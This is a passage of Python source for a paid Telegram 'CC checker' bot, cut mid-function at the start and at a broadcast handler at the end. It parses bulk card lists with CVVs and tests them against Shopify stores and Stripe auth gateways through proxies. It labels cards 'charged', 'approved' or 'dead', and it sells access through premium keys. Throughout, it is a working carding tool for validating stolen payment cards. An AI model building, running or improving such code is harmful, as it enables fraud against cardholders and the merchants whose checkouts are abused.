    return "declined"

def classify_au(r: dict) -> str:
    kind = r.get("Kind", "ERROR")
    return {
        "APPROVED": "approved",
        "LIVE":     "approved",
        "3DS":      "threeds",
        "DECLINED": "dead",
        "ERROR":    "error",
    }.get(kind, "error")

# ══════════════════════════════════════════════════════════════════════════════
# CARD PARSER
# ══════════════════════════════════════════════════════════════════════════════
def parse_card(text: str) -> Optional[str]:
    parts = re.split(r"[|\s:/]+", text.strip())
    if len(parts) < 4 or not (13 <= len(parts[0]) <= 19 and parts[0].isdigit()): return None
    return f"{parts[0]}|{parts[1]}|{parts[2]}|{parts[3]}"

def parse_cards(text: str) -> list:
    return [c for c in (parse_card(l.strip()) for l in text.splitlines()) if c]

def gen_key(plan: str, days: int, max_u: int) -> str:
    slug = "MULTI" if max_u > 1 else "SOLO"
    rand = "".join(random.choices(string.ascii_uppercase+string.digits, k=6))
    return f"{slug}-{rand}-{days}D-{max_u}U"

# ══════════════════════════════════════════════════════════════════════════════
# MESSAGE BUILDERS
# ══════════════════════════════════════════════════════════════════════════════
def _resp_icon(kind: str) -> str:
    return {"charged":"💎","approved":"✅","threeds":"🟡","declined":"❌","error":"🔴"}.get(kind,"⚪")

def build_dashboard(uname, uid, total, done, s, last_cc, last_resp, last_site, gate="SHOPIFY"):
    pct  = f"{(done/total*100):.1f}" if total else "0.0"
    elap = ist_elapsed(s["start_ts"])
    site_short = last_site.replace("https://","").replace("http://","")[:36] if last_site else "—"
    status = "✅ Dᴏɴᴇ" if done >= total else "🔄 Cʜᴇᴄᴋɪɴɢ..."
    body = (
        f"◈ Gᴀᴛᴇ    ▸ <code>{gate}</code>\n"
        f"◈ Sᴛᴀᴛᴜꜱ  ▸ {status}\n"
        f"{D2}\n"
        f"◈ Pʀᴏɢʀᴇꜱꜱ ▸ {pct}% | {done}/{total}\n"
        f"◈ Sɪᴛᴇ    ▸ <code>{site_short}</code>\n"
        f"◈ Cᴄ      ▸ <code>{last_cc}</code>\n"
        f"◈ Rᴇꜱ     ▸ {last_resp}\n"
        f"{D2}\n"
        f"✅ Aᴘᴘʀᴏᴠᴇᴅ ▸ {s['approved']}\n"
        f"💎 Cʜᴀʀɢᴇᴅ  ▸ {s['charged']}\n"
        f"🟡 3Dꜱ      ▸ {s['threeds']}\n"
        f"❌ Dᴇᴀᴅ     ▸ {s['dead']}\n"
        f"⚠️ Eʀʀᴏʀꜱ   ▸ {s['errors']}\n"
        f"{D2}\n"
        f"⏱ Tɪᴍᴇ    ▸ {ist_now()} ({elap})"
    )
    footer = f"👤 @{uname}  [{db_plan_label(uid)}]  •  🤖 {BOT_NAME}"
    return panel(f"CC Cʜᴇᴄᴋᴇʀ — {gate}", body, footer)

def build_hit(uname, uid, cc, result, kind, bin_info, gate="Shopify"):
    icon  = _resp_icon(kind)
    label = {"charged":"Cʜᴀʀɢᴇᴅ 💎","approved":"Aᴘᴘʀᴏᴠᴇᴅ ✅","threeds":"3Dꜱ Rᴇǫᴜɪʀᴇᴅ 🟡"}.get(kind,"Lɪᴠᴇ ✅")
    resp  = result.get("Response","?")
    price = result.get("Price", "")
    curr  = result.get("Currency", "")
    gw    = result.get("Gateway", gate)
    gate_line = f"{gw} ▸ {price} {curr}".strip() if price else gw
    body = (
        f"💳 <code>{cc}</code>\n"
        f"{D2}\n"
        f"◈ Gᴀᴛᴇ  ▸ {gate_line}\n"
        f"◈ Rᴇꜱᴘ  ▸ <b>{resp}</b>\n"
        f"◈ Bɪɴ   ▸ {bin_info}\n"
        f"{D2}\n"
        f"⏱ {ist_now()}"
    )
    footer = f"👤 @{uname} [{db_plan_label(uid)}]  •  🤖 {BOT_NAME}"
    return panel(f"{icon} {label}", body, footer)

def build_results_file(uname, uid, total, start_ts, charged, approved, threeds, dead, err, gate="Shopify") -> str:
    sep  = "═"*55
    dash = "─"*55
    lines = [sep, f"  {BOT_NAME} — {gate.upper()} RESULTS", sep,
             f"Date    : {datetime.now(IST).strftime('%Y-%m-%d %I:%M %p IST')}",
             f"Elapsed : {ist_elapsed(start_ts)}",
             f"User    : @{uname} ({uid}) [{db_plan_label(uid)}]",
             f"Gate    : {gate}", dash,
             f"Total   : {total}",
             f"Charged : {len(charged)}",
             f"Approved: {len(approved)}",
             f"3DS     : {len(threeds)}",
             f"Dead    : {len(dead)}",
             f"Errors  : {len(err)}", sep, ""]
    def _sec(t, items):
        lines.append(f"── {t} ({len(items)}) ──")
        lines.extend(["  " + i for i in items] if items else ["  (none)"])
        lines.append("")
    _sec("💎 CHARGED",  charged)
    _sec("✅ APPROVED", approved)
    _sec("🟡 3DS",      threeds)
    _sec("❌ DEAD",     dead)
    _sec("⚠️ ERRORS",  err)
    lines += [sep, f"  Generated by {BOT_NAME} • {OWNER_TG}", sep]
    return "\n".join(lines)

# ══════════════════════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════════════════════
def kb_main(uid: int) -> types.InlineKeyboardMarkup:
    rows = []
    if uid in ADMIN_IDS:
        rows.append([Btn("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", style="danger", callback_data="adm_panel")])
    rows += [
        [Btn("🔍 Cʜᴇᴄᴋᴇʀ", style="primary", callback_data="menu_checker"),
         Btn("💎 Bᴜʏ Pʀᴇᴍɪᴜᴍ", style="success", callback_data="menu_buy")],
        [Btn("🛠️ Tᴏᴏʟꜱ", style="primary", callback_data="menu_tools"),
         Btn("📊 Sᴛᴀᴛꜱ", style="primary", callback_data="menu_stats")],
        [Btn("📢 Cʜᴀɴɴᴇʟ", style="primary", url=f"https://t.me/{OWNER_CHAN.lstrip('@')}"),
         Btn("🆘 Sᴜᴘᴘᴏʀᴛ", style="primary", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
    ]
    return types.InlineKeyboardMarkup(rows)

def kb_checker() -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("🛒 Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ", style="success", callback_data="gate_shopify")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")],
    ])

def kb_site_mode() -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("🤖 Bᴏᴛ Sɪᴛᴇꜱ", style="primary", callback_data="site_bot"),
         Btn("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", style="primary", callback_data="site_custom")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_checker")],
    ])

def kb_proxy_mode() -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("✅ Wɪᴛʜ Pʀᴏxʏ", style="success", callback_data="pxy_yes"),
         Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_no")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="site_mode_back")],
    ])

def kb_au_proxy() -> types.InlineKeyboardMarkup:
    has = bool(db_proxies())
    if has:
        return types.InlineKeyboardMarkup([
            [Btn("✅ Wɪᴛʜ Pʀᴏxʏ", style="success", callback_data="pxy_yes"),
             Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_no")],
        ])
    return types.InlineKeyboardMarkup([
        [Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_no")],
    ])

def kb_stop(uid: int) -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("⛔ Sᴛᴏᴘ Cʜᴇᴄᴋɪɴɢ", style="danger", callback_data=f"stop_{uid}")]
    ])

def kb_done() -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("✅ Cᴏᴍᴘʟᴇᴛᴇᴅ", style="success", callback_data="noop"),
         Btn("🏠 Mᴇɴᴜ", style="primary", callback_data="menu_main")]
    ])

def kb_admin() -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("👥 Uꜱᴇʀꜱ", style="primary", callback_data="adm_users"),
         Btn("🔑 Kᴇʏꜱ", style="primary", callback_data="adm_keys")],
        [Btn("🌐 Pʀᴏxɪᴇꜱ", style="primary", callback_data="adm_proxies"),
         Btn("🔗 Sɪᴛᴇꜱ", style="primary", callback_data="adm_sites")],
        [Btn("📡 Aᴘɪꜱ", style="primary", callback_data="adm_apis"),
         Btn("🔐 AU Gᴀᴛᴇꜱ", style="primary", callback_data="adm_au")],
        [Btn("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ", style="primary", callback_data="adm_bc")],
        [Btn("🩺 API Hᴇᴀʟᴛʜ", style="success", callback_data="adm_health"),
         Btn("🔄 Sᴡᴇᴇᴘ Pʀᴏxɪᴇꜱ", style="success", callback_data="adm_sweep")],
        [Btn("🏠 Mᴇɴᴜ", style="danger", callback_data="menu_main")],
    ])

def kb_back(target="menu_main") -> types.InlineKeyboardMarkup:
    return types.InlineKeyboardMarkup([
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data=target)]
    ])

# ══════════════════════════════════════════════════════════════════════════════
# BOT
# ══════════════════════════════════════════════════════════════════════════════
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)

def guard_premium(message: types.Message) -> bool:
    uid = message.from_user.id
    db_upsert_user(uid, message.from_user.username)
    if db_is_premium(uid): return True
    bot.reply_to(message, panel("🔒 Pʀᴇᴍɪᴜᴍ Rᴇǫᴜɪʀᴇᴅ",
        "◈ Rᴇᴅᴇᴇᴍ ᴀ ᴋᴇʏ ᴡɪᴛʜ /redeem KEY\n◈ Bᴜʏ ᴀᴛ " + OWNER_TG,
        f"🤖 {BOT_NAME}"))
    return False

def guard_admin(message: types.Message) -> bool:
    if message.from_user.id in ADMIN_IDS: return True
    bot.reply_to(message, "🚫 <b>Aᴅᴍɪɴ Oɴʟʏ.</b>")
    return False

# ══════════════════════════════════════════════════════════════════════════════
# /start
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["start","help"])
def cmd_start(msg: types.Message):
    uid   = msg.from_user.id
    uname = msg.from_user.username or str(uid)
    db_upsert_user(uid, uname)
    plan  = db_plan_label(uid)
    body  = (
        f"◈ Uꜱᴇʀ   ▸ @{uname}\n"
        f"◈ ɪᴅ     ▸ <code>{uid}</code>\n"
        f"◈ Pʟᴀɴ   ▸ {plan}\n"
        f"{D2}\n"
        f"◈ /chk  ▸ Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ\n"
        f"◈ /au   ▸ Sᴛʀɪᴘᴇ AUᴛʜ\n"
        f"◈ /bin  ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n"
        f"{D2}\n"
        f"◈ Oᴡɴᴇʀ  ▸ {OWNER_TG}\n"
        f"◈ Cʜᴀɴ   ▸ {OWNER_CHAN}"
    )
    bot.send_message(msg.chat.id, panel(f"⚡ Wᴇʟᴄᴏᴍᴇ ᴛᴏ {BOT_NAME}", body, "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ"),
                     reply_markup=kb_main(uid))

# ══════════════════════════════════════════════════════════════════════════════
# /redeem
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["redeem"])
def cmd_redeem(msg: types.Message):
    uid   = msg.from_user.id
    uname = msg.from_user.username or str(uid)
    db_upsert_user(uid, uname)
    parts = msg.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(msg, panel("🔑 Rᴇᴅᴇᴇᴍ", "◈ Usage: /redeem KEY")); return
    key = parts[1].strip().upper()
    row, status = db_redeem_key(key, uid)
    if status == "invalid":
        bot.reply_to(msg, panel("❌ Iɴᴠᴀʟɪᴅ Kᴇʏ", f"◈ <code>{key}</code> ɴᴏᴛ ꜰᴏᴜɴᴅ.")); return
    if status == "used":
        bot.reply_to(msg, panel("❌ Kᴇʏ Eхᴘɪʀᴇᴅ", "◈ Tʜɪꜱ ᴋᴇʏ ʜᴀꜱ ʙᴇᴇɴ ꜰᴜʟʟʏ ᴜꜱᴇᴅ.")); return
    db_set_plan(uid, row["plan"], row["days"])
    body = (f"◈ Pʟᴀɴ ▸ <b>{row['plan'].title()}</b>\n"
            f"◈ Dᴀʏꜱ ▸ {row['days']}\n"
            f"◈ Kᴇʏ  ▸ <code>{key}</code>")
    bot.reply_to(msg, panel("✅ Rᴇᴅᴇᴇᴍᴇᴅ!", body))

# ══════════════════════════════════════════════════════════════════════════════
# /chk — Shopify
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["chk"])
def cmd_chk(msg: types.Message):
    if not guard_premium(msg): return
    uid   = msg.from_user.id
    parts = msg.text.strip().split(maxsplit=1)
    if len(parts) > 1:
        card = parse_card(parts[1])
        if card:
            _user_state[uid] = {"cards":[card],"gate":"shopify"}
            bot.reply_to(msg, panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", "◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"), reply_markup=kb_site_mode())
            return
    if msg.reply_to_message:
        rm = msg.reply_to_message
        if rm.document:
            wait = bot.reply_to(msg, "⏳ Rᴇᴀᴅɪɴɢ ꜰɪʟᴇ…")
            file_info = bot.get_file(rm.document.file_id)
            raw = bot.download_file(file_info.file_path).decode("utf-8", errors="ignore")
            cards = parse_cards(raw)
            if not cards:
                bot.edit_message_text("❌ Nᴏ ᴠᴀʟɪᴅ ᴄᴀʀᴅꜱ ꜰᴏᴜɴᴅ.", msg.chat.id, wait.message_id); return
            ok, err = db_check_limit(uid, True, len(cards))
            if not ok:
                bot.edit_message_text(panel("❌ Lɪᴍɪᴛ", f"◈ {err}"), msg.chat.id, wait.message_id); return
            _user_state[uid] = {"cards":cards,"gate":"shopify","wait_id":wait.message_id}
            bot.edit_message_text(panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", f"◈ {len(cards)} ᴄᴀʀᴅꜱ ʀᴇᴀᴅʏ.\n◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"),
                                   msg.chat.id, wait.message_id, reply_markup=kb_site_mode())
            return
        elif rm.text:
            cards = parse_cards(rm.text)
            if cards:
                _user_state[uid] = {"cards":cards,"gate":"shopify"}
                bot.reply_to(msg, panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", f"◈ {len(cards)} ᴄᴀʀᴅꜱ ʀᴇᴀᴅʏ.\n◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"),
                              reply_markup=kb_site_mode())
                return
    bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
        "◈ /chk cc|mm|yy|cvv\n◈ /chk  (ʀᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ)\n◈ /chk  (ʀᴇᴘʟʏ ᴛᴏ ᴛᴇxᴛ ʙʟᴏᴄᴋ)"))

# ══════════════════════════════════════════════════════════════════════════════
# /au — Stripe Auth
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["au"])
def cmd_au(msg: types.Message):
    if not guard_premium(msg): return
    uid   = msg.from_user.id
    parts = msg.text.strip().split(maxsplit=1)

    cards = []
    if len(parts) > 1:
        card = parse_card(parts[1])
        if card: cards = [card]

    if not cards and msg.reply_to_message:
        rm = msg.reply_to_message
        if rm.document:
            wait = bot.reply_to(msg, "⏳ Rᴇᴀᴅɪɴɢ ꜰɪʟᴇ…")
            fi = bot.get_file(rm.document.file_id)
            raw = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
            cards = parse_cards(raw)
            try: bot.delete_message(msg.chat.id, wait.message_id)
            except: pass
        elif rm.text:
            cards = parse_cards(rm.text)

    if not cards:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
            "◈ /au cc|mm|yy|cvv\n"
            "◈ /au  (ʀᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ)\n"
            "◈ Sᴛʀɪᴘᴇ Aᴜᴛʜ Cʜᴇᴄᴋᴇʀ"))
        return

    gws = db_au_gateways()
    if not gws:
        bot.reply_to(msg, panel("❌ Nᴏ AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ Aᴅᴍɪɴ ᴍᴜꜱᴛ ᴀᴅᴅ ᴏɴᴇ ᴠɪᴀ /addau"))
        return

    ok, err = db_check_limit(uid, len(cards) > 1, len(cards))
    if not ok:
        bot.reply_to(msg, panel("❌ Lɪᴍɪᴛ", f"◈ {err}"))
        return

    _user_state[uid] = {"cards": cards, "gate": "au", "site": ""}
    body = (f"◈ Cᴀʀᴅꜱ  ▸ {len(cards)}\n"
            f"◈ Gᴀᴛᴇꜱ  ▸ {len(gws)} ᴀᴠᴀɪʟᴀʙʟᴇ\n"
            f"{D2}\n"
            f"◈ Cʜᴏᴏꜱᴇ ᴘʀᴏxʏ ᴍᴏᴅᴇ:")
    bot.reply_to(msg, panel("🔐 Sᴛʀɪᴘᴇ Aᴜᴛʜ", body), reply_markup=kb_au_proxy())

# ══════════════════════════════════════════════════════════════════════════════
# /bin — autodetect
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["bin"])
def cmd_bin(msg: types.Message):
    db_upsert_user(msg.from_user.id, msg.from_user.username)
    parts = msg.text.strip().split(maxsplit=1)
    raw   = parts[1] if len(parts) > 1 else ""
    if not raw and msg.reply_to_message:
        if msg.reply_to_message.text:
            raw = msg.reply_to_message.text.strip().splitlines()[0] if msg.reply_to_message.text.strip() else ""
        elif msg.reply_to_message.document:
            fi = bot.get_file(msg.reply_to_message.document.file_id)
            txt = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
            raw = txt.strip().splitlines()[0] if txt.strip() else ""

    b6 = _extract_b6(raw)
    if not b6:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
            "◈ /bin 123456\n"
            "◈ /bin 457173xxxxxx\n"
            "◈ /bin 4571730000000000|12|28|123\n"
            "◈ Rᴇᴘʟʏ ᴛᴏ ᴀ ᴄᴀʀᴅ ᴏʀ .ᴛxᴛ ᴡɪᴛʜ /bin"))
        return

    wait = bot.reply_to(msg, "⏳ Lᴏᴏᴋɪɴɢ ᴜᴘ…")
    info = asyncio.run(_lookup_bin(b6))
    bot.edit_message_text(panel("🔎 Bɪɴ Lᴏᴏᴋᴜᴘ",
                                f"◈ Bɪɴ ▸ <code>{b6}</code>\n◈ Iɴꜰᴏ ▸ {info}"),
                          msg.chat.id, wait.message_id)

# ══════════════════════════════════════════════════════════════════════════════
# /binb — bulk bin from reply file
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["binb"])
def cmd_binb(msg: types.Message):
    db_upsert_user(msg.from_user.id, msg.from_user.username)
    if not msg.reply_to_message:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ", "◈ Rᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ᴡɪᴛʜ /binb"))
        return
    rm = msg.reply_to_message
    if rm.document:
        fi = bot.get_file(rm.document.file_id)
        raw = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
    elif rm.text:
        raw = rm.text
    else:
        bot.reply_to(msg, panel("❌", "◈ Nᴏ ᴛᴇxᴛ ᴛᴏ ʀᴇᴀᴅ.")); return

    bins = []
    for line in raw.splitlines():
        b = _extract_b6(line.strip())
        if b and b not in bins: bins.append(b)
    if not bins:
        bot.reply_to(msg, panel("❌", "◈ Nᴏ BINs ꜰᴏᴜɴᴅ.")); return

    async def _run():
        return await asyncio.gather(*[_lookup_bin(b) for b in bins[:50]])

    infos = asyncio.run(_run())
    lines = [f"◈ <code>{b}</code> ▸ {i}" for b, i in zip(bins[:50], infos)]
    body  = "\n".join(lines) + f"\n{D2}\n◈ Tᴏᴛᴀʟ ▸ {len(bins[:50])}"
    bot.reply_to(msg, panel(f"🔎 Bɪɴ Bᴜʟᴋ ({len(bins[:50])})", body))

# ══════════════════════════════════════════════════════════════════════════════
# ADMIN — generic
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["genkey"])
def cmd_genkey(msg: types.Message):
    if not guard_admin(msg): return
    parts = msg.text.strip().split()
    if len(parts) < 4:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ", "◈ /genkey [plan] [days] [max_users] [qty=1]")); return
    plan, days, max_u = parts[1], int(parts[2]), int(parts[3])
    qty = int(parts[4]) if len(parts) > 4 else 1
    keys = []
    for _ in range(qty):
        k = gen_key(plan, days, max_u)
        db_save_key(k, plan, days, max_u, msg.from_user.id)
        keys.append(k)
    keys_txt = "\n".join(f"◈ <code>{k}</code>" for k in keys)
    body = (f"◈ Pʟᴀɴ ▸ {plan.title()}\n◈ Dᴀʏꜱ ▸ {days}\n"
            f"◈ Mᴀx Uꜱᴇʀꜱ ▸ {max_u}\n◈ Qᴛʏ ▸ {qty}\n{D2}\n{keys_txt}\n{D2}\n"
            f"💡 /redeem KEY")
    bot.reply_to(msg, panel("🔑 Kᴇʏꜱ Gᴇɴᴇʀᴀᴛᴇᴅ", body, f"🤖 {BOT_NAME}  •  {OWNER_TG}"))

@bot.message_handler(commands=["adduser"])
def cmd_adduser(msg: types.Message):
    if not guard_admin(msg): return
    parts = msg.text.strip().split()
    if len(parts) < 4:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ", "◈ /adduser [uid] [plan] [days]")); return
    target, plan, days = int(parts[1]), parts[2], int(parts[3])
    db_upsert_user(target, "")
    db_set_plan(target, plan, days)
    bot.reply_to(msg, panel("✅ Uꜱᴇʀ Uᴘᴅᴀᴛᴇᴅ",
        f"◈ UID  ▸ <code>{target}</code>\n◈ Pʟᴀɴ ▸ {plan}\n◈ Dᴀʏꜱ ▸ {days}"))

@bot.message_handler(commands=["ban"])
def cmd_ban(msg: types.Message):
    if not guard_admin(msg): return
    parts = msg.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(msg, "Usage: /ban [uid]"); return
    target = int(parts[1])
    with _dbl, dbc() as c:
        c.execute("UPDATE users SET plan='banned',expires=0 WHERE uid=?", (target,))
    bot.reply_to(msg, panel("🔨 Bᴀɴɴᴇᴅ", f"◈ UID ▸ <code>{target}</code>"))

@bot.message_handler(commands=["addsite"])
def cmd_addsite(msg: types.Message):
    if not guard_admin(msg): return
    uid  = msg.from_user.id
    text = ""
    if msg.reply_to_message:
        rm = msg.reply_to_message
        if rm.document:
            fi  = bot.get_file(rm.document.file_id)
            text = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
        elif rm.text:
            text = rm.text
    if not text and len(msg.text.strip().split()) > 1:
        text = " ".join(msg.text.strip().split()[1:]).replace(",","\n")
    if not text.strip():
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
            "◈ /addsite https://store.com\n◈ Rᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ ᴡɪᴛʜ /addsite")); return
    urls, added = [], 0
    for line in text.splitlines():
        u = line.strip().rstrip("/")
        if not u: continue
        if not u.startswith("http"): u = "https://" + u
        urls.append(u)
        if db_add_site(u, uid): added += 1
    _refresh_sites()
    bot.reply_to(msg, panel("✅ Sɪᴛᴇꜱ Aᴅᴅᴇᴅ",
        f"◈ Aᴅᴅᴇᴅ ▸ {added}/{len(urls)}\n◈ Tᴏᴛᴀʟ  ▸ {len(db_all_sites())}"))

@bot.message_handler(commands=["addpxy"])
def cmd_addpxy(msg: types.Message):
    if not guard_admin(msg): return
    uid  = msg.from_user.id
    text = ""
    if msg.reply_to_message:
        rm = msg.reply_to_message
        if rm.document:
            fi  = bot.get_file(rm.document.file_id)
            text = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
        elif rm.text:
            text = rm.text
    if not text and len(msg.text.strip().split()) > 1:
        text = " ".join(msg.text.strip().split()[1:]).replace(",","\n")
    if not text.strip():
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
            "◈ /addpxy host:port\n◈ Rᴇᴘʟʏ ᴛᴏ .ᴛxᴛ ꜰɪʟᴇ ᴡɪᴛʜ /addpxy")); return
    added = 0
    for line in text.splitlines():
        p = normalise_proxy(line)
        if p and db_add_proxy(p, uid): added += 1
    bot.reply_to(msg, panel("✅ Pʀᴏxɪᴇꜱ Aᴅᴅᴇᴅ",
        f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Aʟɪᴠᴇ  ▸ {len(db_proxies())}"))

@bot.message_handler(commands=["addapi"])
def cmd_addapi(msg: types.Message):
    if not guard_admin(msg): return
    text = ""
    if msg.reply_to_message and msg.reply_to_message.text:
        text = msg.reply_to_message.text
    elif len(msg.text.strip().split()) > 1:
        text = " ".join(msg.text.strip().split()[1:])
    added = 0
    for line in text.splitlines():
        u = line.strip()
        if not u: continue
        if not u.startswith("http"): u = "https://" + u
        if db_add_api("shopify", u): added += 1
    _refresh_api()
    bot.reply_to(msg, panel("✅ Aᴘɪꜱ Aᴅᴅᴇᴅ",
        f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ  ▸ {len(db_apis('shopify', alive_only=False))}"))

@bot.message_handler(commands=["delapi"])
def cmd_delapi(msg: types.Message):
    if not guard_admin(msg): return
    parts = msg.text.strip().split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ",
            "◈ /delapi <url>\n"
            "◈ /delapi parked   → ᴘᴜʀɢᴇ ᴀʟʟ ᴘᴀʀᴋᴇᴅ APIs")); return
    arg = parts[1].strip()
    if arg.lower() == "parked":
        n = db_purge_parked_apis("shopify")
        _refresh_api()
        bot.reply_to(msg, panel("🗑 Pᴀʀᴋᴇᴅ APIs Pᴜʀɢᴇᴅ", f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {n}"))
        return
    n = db_delete_api(arg, "shopify")
    _refresh_api()
    bot.reply_to(msg, panel("🗑 API Dᴇʟᴇᴛᴇᴅ" if n else "❌ Nᴏᴛ Fᴏᴜɴᴅ",
        f"◈ URL ▸ <code>{arg}</code>"))

@bot.message_handler(commands=["apihealth"])
def cmd_apihealth(msg: types.Message):
    if not guard_admin(msg): return
    wait = bot.reply_to(msg, "🩺 Pʀᴏʙɪɴɢ APIs…")
    alive, dead = asyncio.run(_health_all_apis("shopify", notify_cid=0))
    try:
        bot.edit_message_text(panel("📡 API Hᴇᴀʟᴛʜ",
            f"◈ Aʟɪᴠᴇ   ▸ {alive}\n◈ Pᴀʀᴋᴇᴅ ▸ {dead}\n⏱ {ist_now()}"),
            msg.chat.id, wait.message_id)
    except: pass

# ══════════════════════════════════════════════════════════════════════════════
# ADMIN — AU
# ══════════════════════════════════════════════════════════════════════════════
@bot.message_handler(commands=["addau"])
def cmd_addau(msg: types.Message):
    if not guard_admin(msg): return
    text = ""
    if msg.reply_to_message and msg.reply_to_message.text:
        text = msg.reply_to_message.text
    elif len(msg.text.strip().split(maxsplit=1)) > 1:
        text = msg.text.strip().split(maxsplit=1)[1]

    if not text.strip():
        bot.reply_to(msg, panel("📌 Uꜱᴀɢᴇ — AU Gᴀᴛᴇᴡᴀʏ",
            "◈ /addau name|pk_key|ajax_url|nonce|cookies\n"
            f"{D2}\n"
            "◈ Cᴏᴏᴋɪᴇꜱ: <code>k1=v1;k2=v2</code>"))
        return

    added = 0; errors = []
    for line in text.splitlines():
        line = line.strip()
        if not line: continue
        parts = line.split("|")
        if len(parts) < 4:
            errors.append(f"skip: {line[:40]}"); continue
        name       = parts[0].strip()
        pk_key     = parts[1].strip()
        ajax_url   = parts[2].strip()
        nonce      = parts[3].strip()
        cookies_raw = parts[4].strip() if len(parts) > 4 else ""
        cookies_json = "{}"
        if cookies_raw:
            if cookies_raw.startswith("{"):
                cookies_json = cookies_raw
            else:
                cookie_dict = {}
                for pair in cookies_raw.split(";"):
                    pair = pair.strip()
                    if "=" in pair:
                        k, v = pair.split("=", 1)
                        cookie_dict[k.strip()] = v.strip()
                cookies_json = json.dumps(cookie_dict)
        if db_add_au_gateway(name, pk_key, ajax_url, nonce, cookies_json):
            added += 1
        else:
            errors.append(f"fail: {name}")

    body = f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ ▸ {len(db_au_gateways(False))}"
    if errors:
        body += f"\n{D2}\n" + "\n".join(errors[:5])
    bot.reply_to(msg, panel("✅ AU Gᴀᴛᴇᴡᴀʏꜱ Aᴅᴅᴇᴅ", body))

@bot.message_handler(commands=["delau"])
def cmd_delau(msg: types.Message):
    if not guard_admin(msg): return
    parts = msg.text.strip().split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(msg, "Usage: /delau <name>"); return
    name = parts[1].strip()
    n = db_del_au_gateway(name)
    bot.reply_to(msg, panel("🗑 AU Gᴀᴛᴇᴡᴀʏ Dᴇʟᴇᴛᴇᴅ" if n else "❌ Nᴏᴛ Fᴏᴜɴᴅ",
        f"◈ Nᴀᴍᴇ ▸ <code>{name}</code>"))

@bot.message_handler(commands=["aukeys", "augates"])
def cmd_aukeys(msg: types.Message):
    if not guard_admin(msg): return
    gws = db_au_gateways(False)
    if not gws:
        bot.reply_to(msg, panel("📡 AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ Nᴏɴᴇ ᴄᴏɴꜰɪɢᴜʀᴇᴅ.")); return
    lines = []
    for g in gws:
        status = "✅" if g.get("enabled") else "❌"
        pk_full = g["pk_key"] or "(none)"
        pk_short = pk_full[:24] + "..." if len(pk_full) > 27 else pk_full
        lines.append(f"{status} <code>{g['name']}</code>\n   ▸ {pk_short}")
    bot.reply_to(msg, panel(f"📡 AU Gᴀᴛᴇᴡᴀʏꜱ ({len(gws)})", "\n".join(lines)))

# ══════════════════════════════════════════════════════════════════════════════
# /broadcast
# ══════════════════════════════════════════════════════════════════════════════
